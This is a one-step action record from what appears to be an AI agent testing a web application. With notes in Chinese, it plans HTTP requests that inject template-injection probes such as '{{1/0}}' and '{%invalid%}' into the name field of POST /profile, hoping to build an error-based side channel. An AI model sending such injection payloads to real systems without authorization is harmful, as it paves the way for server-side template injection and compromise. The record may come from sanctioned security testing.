# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 测试POST /profile响应是否因模板错误返回500，若成功则建立错误侧信道

## Params

```json
{"@action":"tool_compose","human_readable_thought":"测试POST /profile响应是否因模板错误返回500，若成功则建立错误侧信道","identifier":"probe_profile_ssti_error","next_movements":[{"id":"bool_channel_test","op":"doing"},{"content":"POST /profile 注入会导致模板运行时错误的payload，观察是否从302变为500，建立错误推断侧信道","id":"test_error_based_ssti","op":"add"}],"tool_compose_payload":"[{\"call_id\":\"profile_error_div\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /profile name={{1/0}} 触发除零错误，观察是否返回500（vs正常302）\",\"depends_on\":[]},{\"call_id\":\"profile_error_syntax\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /profile name={%invalid%} 触发语法错误，观察是否500\",\"depends_on\":[]},{\"call_id\":\"profile_baseline\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /profile name=normal 基准对照，确认正常返回302\",\"depends_on\":[]}]"}
```

